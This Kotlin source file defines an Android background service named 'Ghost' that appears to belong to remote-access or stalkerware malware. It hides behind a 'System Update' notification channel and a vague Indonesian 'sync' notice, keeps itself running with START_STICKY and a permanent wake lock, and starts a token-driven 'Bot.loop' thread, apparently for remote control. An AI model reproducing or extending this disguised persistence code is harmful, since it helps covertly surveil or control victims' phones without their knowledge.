package com.sys.upd
import android.app.*
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.PowerManager

class Ghost : Service() {
    companion object {
        fun up(c: Context) {
            val i = Intent(c, Ghost::class.java)
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i) else c.startService(i)
        }
    }
    override fun onBind(i: Intent?) = null
    override fun onCreate() {
        super.onCreate()
        val ch = NotificationChannel("sys", "System Update", NotificationManager.IMPORTANCE_LOW)
        ch.setShowBadge(false)
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        val n = Notification.Builder(this, "sys")
            .setSmallIcon(R.drawable.ic_notif).setContentTitle("Sinkronisasi")
            .setContentText("Konfigurasi sistem").setOngoing(true).build()
        startForeground(1, n)
        (getSystemService(POWER_SERVICE) as PowerManager)
            .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "g").apply { setReferenceCounted(false); acquire() }
        if (Cfg.token(this).isNotEmpty()) Thread { Bot.loop(this) }.start()
    }
    override fun onStartCommand(i: Intent?, f: Int, s: Int) = START_STICKY
}